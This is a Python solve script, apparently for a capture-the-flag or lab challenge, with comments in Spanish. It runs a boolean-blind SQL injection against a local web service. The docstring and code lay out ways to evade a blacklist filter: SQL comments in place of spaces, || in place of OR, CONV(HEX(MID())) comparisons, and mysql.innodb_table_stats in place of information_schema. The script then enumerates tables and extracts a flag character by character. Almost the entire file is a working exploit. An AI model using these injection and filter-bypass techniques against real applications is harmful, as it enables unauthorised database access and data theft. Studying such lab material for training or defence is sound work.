#!/usr/bin/env python3
"""Exploit de referencia -- ETAPA B (con filtro de lista negra).

Mismo oraculo booleano que la etapa A, pero ahora el idx pasa por _filter().
Hay que reescribir cada tecnica evitando las palabras/caracteres prohibidos:

    espacio            ->  /**/            (comentario SQL como separador)
    OR                 ->  ||              (OR logico en MySQL/MariaDB)
    substr / ascii     ->  MID + CONV(HEX(...))  (comparacion numerica, sin comillas)
    information_schema ->  mysql.innodb_table_stats   ("information" contiene "or")

Precedencia: `idx=-1||length(...)=N` se evalua como
`(idx=-1) OR (length(...)=N)`, porque `=` tiene mayor precedencia que `||`.

Fases:
  1. Enumerar los nombres de tabla (sin information_schema) y localizar la del flag.
  2. Extraer el flag de esa tabla.

Uso:  python3 solve.py [http://127.0.0.1:8011]
"""
import sys
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8011"


def oracle(expr_eq_value: str) -> bool:
    """True si la expresion inyectada (de la forma `<expr>=<valor>`) es verdadera."""
    payload = f"-1||{expr_eq_value}"
    r = requests.post(f"{URL}/read", data={"idx": payload}).json()
    return r.get("message") == "ok"


def find_length(inner: str) -> int:
    n = 0
    while True:
        if oracle(f"length(({inner}))={n}"):
            return n
        n += 1


def extract(inner: str, length: int) -> str:
    out = ""
    for i in range(1, length + 1):
        for c in range(0x20, 0x7f):
            # CONV(HEX(MID(inner,i,1)),16,10) == codigo ASCII del caracter i
            if oracle(f"CONV(hex(mid(({inner}),{i},1)),16,10)={c}"):
                out += chr(c)
                break
        print(f"\r[{i}/{length}] {out}", end="", flush=True)
    print()
    return out


if __name__ == "__main__":
    # Fase 1: enumerar tablas sin information_schema.
    tables_expr = ("select/**/group_concat(table_name)/**/from"
                   "/**/mysql.innodb_table_stats")
    n = find_length(tables_expr)
    print("longitud de la lista de tablas:", n)
    tables = extract(tables_expr, n)
    print("tablas:", tables)

    flag_table = next(t for t in tables.split(",") if "flag" in t)
    print("tabla del flag:", flag_table)

    # Fase 2: extraer el flag de esa tabla.
    flag_expr = f"select/**/flag/**/from/**/{flag_table}"
    n = find_length(flag_expr)
    print("longitud del flag:", n)
    print("FLAG:", extract(flag_expr, n))
